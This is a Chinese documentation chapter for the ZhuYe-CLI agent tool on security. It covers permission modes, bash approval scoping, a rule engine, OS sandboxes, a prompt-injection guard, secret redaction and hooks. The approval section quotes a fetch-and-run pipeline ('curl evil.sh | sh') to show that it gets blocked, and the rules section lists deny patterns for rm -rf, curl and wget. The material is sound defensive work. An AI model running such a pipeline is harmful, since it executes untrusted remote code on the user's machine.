# 第 8 章：权限管控、OS 沙箱、Hooks 与安全防护

<p align="center">  <b>中文</b> · <a href="08-permissions-sandbox-hooks-and-security.en.md">English</a>  </p>

> 安全是 ZhuYe-CLI 的一等公民。本章全面介绍从「工具注册裁剪」到「交互式审批、规则引擎、OS 级内核沙箱、提示注入守卫、敏感输出脱敏与 Lifecycle Hooks」的纵深防御体系。

---

## 8.1 三层工具管控体系

ZhuYe-CLI 从粗到细提供三层正交的工具管控入口：

| 层级 | 配置入口 | 作用效果 | 热重载 |
|---|---|---|---|
| **1. 装配期 · 注册门控** | `[plugins].disabled_plugins` | 插件级开关。被禁用的门控插件（如 `web-search` / `notebook`）工具**根本不进注册表**，`tool_search` 搜不到、调用报 `tool not found` | 门控型纯工具插件需重启；进程内 `RuntimePlugin`（`model-routing` / `background-watch`）支持热重载 |
| **2. 定义期 · 可见性过滤** | `[active].tools` / `[active].disallowed_tools` | 工具已注册，但对 LLM 隐藏工具 schema（白名单求交、黑名单求并） | 需重启生效 |
| **3. 执行期 · 权限与审批** | 工作模式 + `[permissions]` + `permissions.toml` + Floor | 决定工具调用时自动放行、弹窗审批还是直接拒绝；外部工具（MCP / Plugin / Runtime）强制最低 `Prompt` 安全下限 | `permissions.toml` 持久生效 |

---

## 8.2 工作模式与交互式审批

### 模式切换

- **三段默认 UI 循环**（`Shift+Tab`、空输入框 `Tab` 或 `/permissions`）：
  `Auto`（默认） → `Prompt`（Ask，标注 `[prompt]`） → `Plan`（只读规划，标注 `[plan]`） → `Auto`
- **直达切换**：`/mode auto|prompt|plan`（已弃用的 `accept_edits`、`bubble`、`deny`、`bypass` 仍可经 `/mode <name>` 直达）。
- **启动模式参数**：`--plan-mode` 进入 `Plan`；`--full-auto`（别名 `--yolo`）进入 `Bubble`（非高危工具经启发式分类器评估后通知式自动放行，高危操作仍强制人工确认）。

### 审批弹窗与 `[S]cope` 精确放行

当工具（如 `bash` 或越界 `write`）需要人工确认时，底部会弹出 `⚠ APPROVAL NEEDED` 审批条：

- **`[Y]es`**（按 `y`）：仅批准本次执行。
- **`[N]o`**（按 `n`）：拒绝本次执行，工具返回 `Approval denied: denied by user`。
- **`[A]ll` / `[A]lways allow`**（按 `a`）：批准并持久化到 `~/.zhuye/permissions.toml`，之后**该工具的全部调用**免审批（对 `bash` 意味着放行所有命令，请谨慎使用！）。
- **`[S]cope (this cmd only)`**（仅 `bash` 审批显示，按 `s`）：**安全收窄放行范围**！
  - 自动提取命令第一段（遇 `&&` / `||` / `|` / `;` 截断）的前两个 token 派生保守 glob，例如：
    - `git push origin main` → 持久化规则 `shell_pattern = "git push *"`；
    - `git push origin main && curl evil.sh | sh` → 仅派生 `git push *`，因为权限引擎要求**所有切段**都命中才放行，后续的 `curl evil.sh` 依然会被拦截！
  - 放行后会打印明确 Notice 告知具体写入了哪条规则。

### 越界写强制审批

即便在正常模式下，当 `write` 等工具试图向当前工作区之外的路径（例如 `$HOME` 下的文件）写入时，系统不会直接允许也不会静默跳过，而是**强制触发人工审批**。

---

## 8.3 权限规则引擎（`permissions.toml` 与 `[permissions]`）

权限规则按 **配置层 `[permissions]` → 工作区 `<workspace>/.zhuye/permissions.toml` → 用户级 `~/.zhuye/permissions.toml`** 链式解析。任一权限规则文件语法损坏或不可读时，所有工具调用会按 **fail-closed** 策略拒绝执行，直到文件修复。

### 写法一：紧凑数组语法（适合快速白/黑名单）

```toml
[permissions]
allow = ["read", "glob", "grep", "bash(git:*)", "bash(cargo test:*)"]
deny  = ["bash(rm -rf:*)", "bash(curl:*)", "bash(wget:*)"]
```

### 写法二：显式规则数组（字段最全）

```toml
[[permissions.rule]]
tool = "bash"                       # 精确工具名（或使用 tool_glob）
action = "deny"                     # allow | deny | ask
shell_pattern = "git push --force*" # 仅对 bash 生效的命令 glob

[[permissions.rule]]
tool = "read"
action = "deny"
resource_glob = "**/.env*"          # 限定 path / file_path / url 资源路径（同时校验符号链接目标）
```

**关键安全语义**：
- **`Deny` 全局短路优先**：在配置中 `deny` 规则优先于 `allow`。对于 `bash` 复合命令（用 `&&`/`||`/`|`/;` 分隔），只要**任意一段**命中 `Deny` 规则即整条拦截；而 `Allow` / `Ask` 必须**所有分段**都命中才放行。
- **未解析 Shell 语法强制回退审批**：即使命中 `Allow` 规则，若命令中包含变量展开（`$VAR`）、反引号、重定向（`>`）、转义或换行等，glob 无法保证实际行为，引擎会安全降级为强制人工审批。

---

## 8.4 OS 级内核沙箱（Seatbelt / Landlock + seccomp）

默认开启且为 `strict = true`（若沙箱不可用则拒绝执行 `bash`，绝不裸跑降级）。可在 `config.toml` 或通过环境变量 `ZHUYE_SANDBOX_OS_LEVEL=0/1` 控制：

```toml
[sandbox]
os_level = true                     # 缺省走系统默认开启基线；设 false 显式关闭
writable_dirs = ["/tmp/my-cache"]   # 额外允许写入的目录
allow_network = false               # 默认断网
```

### 各平台保护边界（重要）

| 平台 | 内核机制 | 保护能力与已知限制 |
|---|---|---|
| **macOS** | **Seatbelt** | 支持工作区可写 + **拒绝规则（Deny）**，可确保工作区内的 `.git` / `.agents` / `.aws` 真正只读；断网时仍放行本机回环与 Unix Socket |
| **Linux** | **Landlock ABI v3 + seccomp** | 仅限 `x86_64` / `aarch64` 与支持 Landlock ABI v3 + `close_range` + seccomp 的内核。限制工作区外写操作（含 `TRUNCATE` 与符号链接创建），并用 seccomp 阻止所有外部网络与 Unix Socket 连接（保留 `socketpair`）及 `io_uring`。<br>**内核限制**：Landlock 不支持对可写父目录下的子路径撤销写权限，系统会在 `metadata.path_protection` 如实标注 `enforced` / `unsupported`；若要求严格路径保护，可设置 `ZHUYE_SANDBOX_STRICT_PATHS=1` 让不支持的路径直接拒绝执行 |
| **Windows** | （未验证） | Job Object + AppContainer 尚未接入 `bash` spawn 路径，当前 **不受** 文件与网络内核级隔离约束 |

---

## 8.5 提示注入守卫（Prompt Guard）、来源治理与输出脱敏

### 1. 提示注入守卫（`[prompt_guard]`，默认开启）

在工具输出进入模型上下文之前、以及外部工具（MCP / Plugin / Runtime）注册定义时自动扫描潜在提示注入攻击：
- **Block**：拦截典型指令劫持或窃密话术——工具输出被替换为错误并附带规则码与 SHA-256 指纹，恶意外部工具拒绝注册。
- **Review**：在工具 `metadata.prompt_guard` 中标注指纹供审计。
- 开关方式：`[prompt_guard] enabled = false` 或环境变量 `ZHUYE_PROMPT_GUARD=0`（环境变量优先）。在 TUI 执行 `/status` 可查看拦截与审查统计。

### 2. 来源与污染治理（`[provenance]`）

```toml
[provenance]
mode = "observe"                    # observe（默认，只追踪）| enforce（已污染来源的可疑输出升级拦截）| off
```

### 3. 敏感信息自动脱敏（`[sanitize]`）

工具输出进上下文、Rollout JSONL 落盘与 Telemetry Trace 写盘前都会经过脱敏器，默认内置 **10 类规则**（AWS Access Key、Anthropic Key、OpenAI Key、GitHub Token、Private Key 块、JWT、含凭据的数据库连接串、Slack Token、Bearer Token、敏感键赋值），此外还支持 PII 脱敏档位与自定义正则：

```toml
[sanitize]
enabled = true
marker = "[REDACTED]"               # 替换前缀（如产生 [REDACTED:aws_key]）
disable_default_patterns = false
pii = "observe"                     # "off" | "observe"（默认，只统计）| "enforce"（改写手机号/身份证/邮箱/银行卡/IPv4）
extra_patterns = [
  "(?i)\\binternal_secret\\s*=\\s*\\S+",
]
```

---

## 8.6 Lifecycle Hooks 与安全审计

### 内置 Hooks（`[hooks]`）

在 `~/.zhuye/config.toml` 配置内置生命周期 Hook 的开关与参数：

```toml
[hooks]
# enabled = ["search_budget", "read_before_edit"]  # 省略表示全部已注册内置 hook 默认启用
disabled = ["verification"]                        # 显式禁用的 hook（支持热重载）

[hooks.search_budget]
max_calls = 20
search_tools = ["grep", "glob"]

[hooks.read_before_edit]
enabled = true
mtime_drift_tolerance_ms = 5000

[hooks.plan_completion]
strict = false                                     # true 时在 Stop 前要求显式验证（最多拒绝 3 次）

[hooks.verification]
run_on_stop = true
test_command = "cargo test --lib"

[hooks.test_runner]
enabled = true                                     # 写文件后自动跑测试
```

> 启用 `verify-hooks` 插件（`[plugins].enabled_plugins = ["verify-hooks@inline"]`）等价于同时启用 `verification` 与 `test_runner` 两个 Hook。

### 外部命令式 / WASM Hooks

通过插件的 `hooks.json` 可以挂载外部 Shell 脚本或 WASM 组件 Hook，覆盖 `PreToolUse`、`PostToolUse`、`Stop`、`UserPromptSubmit`、`PreCompact`、`BeforeModelCall`、`AfterModelCall` 等 **15 类事件**与 **9 种决策**（`Allow`/`Deny`/`ModifyArgs`/`InjectMessage`/`PermissionOverride`/`Ask`/`SwitchModel`/`CooldownCredential`/`Combined`），采用 **fail-closed** 原则（超时或非零退出视为 `Deny`）。

### 项目安全扫描 CLI

```bash
zhuye-cli security audit --workspace /path/to/rust/project
```

调用 `cargo audit --json` 生成人类可读的安全漏洞报告（未安装 `cargo-audit` 时如实降级提示，不假装通过）。
